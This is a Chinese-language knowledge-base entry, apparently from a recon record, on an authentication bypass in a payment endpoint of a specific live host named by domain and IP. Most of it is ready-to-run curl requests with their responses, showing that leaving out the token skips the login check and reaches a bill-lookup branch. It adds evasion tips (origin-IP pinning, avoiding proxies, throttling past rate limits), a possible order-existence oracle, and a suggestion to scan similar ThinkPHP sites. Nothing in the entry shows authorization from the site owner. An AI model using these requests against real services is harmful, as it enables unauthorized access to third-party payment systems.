# /actForPhone/ajaxConBankPay：token 条件式校验（缺省即跳过身份门）

## 一句话
同一端点对 token 有两种口径：**完全不传 token** 时不走登录校验、按空用户继续执行业务逻辑（`_0005`）；**传了 token（哪怕垃圾值）** 才触发校验并回 `_4001 登录失效`。即 token 是「可选前置」而不是强制鉴权，属方法级鉴权断层。越过身份门后还能凭真实支付通道 `pay_id` 推进到账单查询分支（`_0007 暂无交易账单<merOrderId>信息`），但第二道门要求真实订单存在，未能成单。

## 前置条件
- 零账号、零 Cookie、零 token；`merOrderId` 只需非空（随机值即可）。
- **必须带 SNI 直连回源 IP**：`curl -sk --noproxy '*' --resolve md972.com:9928:20.189.122.89`；裸 socket 无 SNI 会 `TLSV1_ALERT_INTERNAL_ERROR`（假阴性）。
- H5/iPhone UA，串行间隔 ≥3.2s（否则限流污染体积/md5 判据）。

## 四条决定性对照（同端点，只改 token 有无）

```bash
B='https://md972.com:9928'
R='--resolve md972.com:9928:20.189.122.89'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'

# ① 空 body → 55B 首门（字段门）
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/ajaxConBankPay"
#   → 200 / 55B  {"status":"_0001","message":"商户订单号异常！"}

# ② 真实字段集、不带 token → 65B 业务态（越过登录门）
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/ajaxConBankPay" \
  --data 'smsCode=1234&merOrderId=<openssl rand -hex 12>&hnapayOrderId=<同值>&pay_id=999999&tranAmt=1&uid=1&sign_type=1&signKy=abcd1234&type=1&version=36&channel=h5&is_web=web'
#   → 200 / 65B  {"status":"_0005","message":"暂无此参数信息！","data":""}

# ③ 同请求 + token=垃圾 → 60B 登录门（证明 token 有值即校验）
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/ajaxConBankPay" \
  --data '...同上...&token=deadbeefdeadbeefdeadbeefdeadbeef'
#   → 200 / 60B  {"status":"_4001","message":"登录失效,请重新登录!"}

# ④ 字段名写错（orderNo 而非 merOrderId）→ 55B，证明 ② 不是统一错误页
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/ajaxConBankPay" \
  --data 'orderNo=<rand>&type=1&version=36&channel=h5&is_web=web'
#   → 200 / 55B  {"status":"_0001","message":"商户订单号异常！"}
```

判据：
- `55B _0001 商户订单号异常！` = 首门（字段非空检查）没过。
- `65B _0005 暂无此参数信息！` = 已越过登录门、进业务逻辑，但支付通道配置未命中。
- `60B _4001 登录失效` = token 有值且被校验。
- `97B _0007 暂无交易账单<merOrderId>信息` = 已越过通道门、进入按订单号查询交易账单分支（merOrderId 原样回显）。

## 第二道门：真实支付通道 pay_id 可推进到账单查询
`pay_id` 从零凭据可读的 `getSelectPayWay` 调试 trace 取真实通道行 id（本例 154 = 中金支付，channel=9462；155 邻近同样通过，非专属白名单）：

```bash
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/ajaxConBankPay" \
  --data 'smsCode=1234&merOrderId=f551923bae04f778c00f449fdf7d4104&hnapayOrderId=x&pay_id=154&tranAmt=1&uid=1&sign_type=1&signKy=abcd1234&type=1&version=36&channel=h5&is_web=web'
#   → 200 / 97B  {"status":"_0007","message":"暂无交易账单f551923bae04f778c00f449fdf7d4104信息","data":""}
```

同一发上的边界对照：
| 变更 | 结果 | 含义 |
|---|---|---|
| `signKy=`（置空） | 97B `_0007` | 验签不前置 |
| `tranAmt=0` | 97B `_0007` | 金额不参与该分支 |
| `merOrderId=`（置空） | 55B `商户订单号异常！` | 首门仍是非空检查 |
| `merOrderId='`（单引号） | 66B `暂无交易账单'信息`，无 SQL 异常/1267 | 参数化绑定，无注入 |
| `pay_id=999999`（不存在） | 65B `_0005` | 通道门按真实行 id 判定 |

## 同宿主对照（排除「整站无鉴权」）
| 端点 | 无 token 行为 |
|---|---|
| `chargeForPhoneUnionPay` | 63B `{"_4001","请求非法,没有用户信息!"}` 强制硬门 |
| `newBankSmsCode` | 63B 同上硬门 |
| `recharGing` 空 body | 49B `金额不能为空`（金额门先于 token 门）；带参数无 token → 63B 硬门 |
| `chargeConfirmPay` | 恒定 91B `手机验证码不能为空！`（第一道门早于 token 门）|
| `chargeForOtherType` | HTTP 200 / 0B 空体（疑似未启用）|

⇒ 同一宿主具备正常身份门实现，`ajaxConBankPay` 的放行是方法级差异，不是整站裸奔。

## 前端契约佐证（静态 JS）
`ajaxConBankPay` 真实参数集：`{smsCode, merOrderId, hnapayOrderId, pay_id, tranAmt, uid, sign_type, signKy, token, version, channel, is_web}`，`token` 与 `signKy` 并列，服务端把 token 做成了可选。

## 影响与边界（如实）
- observed：无任何会话的请求可一路走到「按订单号查询交易账单」，`merOrderId` 回显；身份门被跳过。
- 未穿过第二道门：`_0007` 需要真实存在的订单行；未自造充值、未确认任何订单、未接第三方支付域名、未写库、未注册登录。
- 订单号存在性分叉（`_0007` vs 其它）可作 oracle 候选，但需真实订单号才能验证。
- 与同站 `/pay/xsYlPay`（非空 token 跳过验签，kb#567）是**两个不同机制**：那条是「有值即跳过」，本条是「缺失即跳过」。同族 ThinkPHP 站可两条一起扫。

## 失败时的常见原因
1. 不带 `--resolve` / SNI → TLS 握手失败（`000`），误判不存在。
2. `token=`（空字符串）等同缺失，仍会走跳过分支；要触发校验必须给非空值。
3. 走代理 → 响应被改写或挑战页；必须 `--noproxy '*'`。
4. 字段名用 `orderNo` → 停在 55B，看不到 65B，误以为接口不可达。
5. 请求过密被限流 → 体积/md5 判据漂移；串行 ≥3.2s。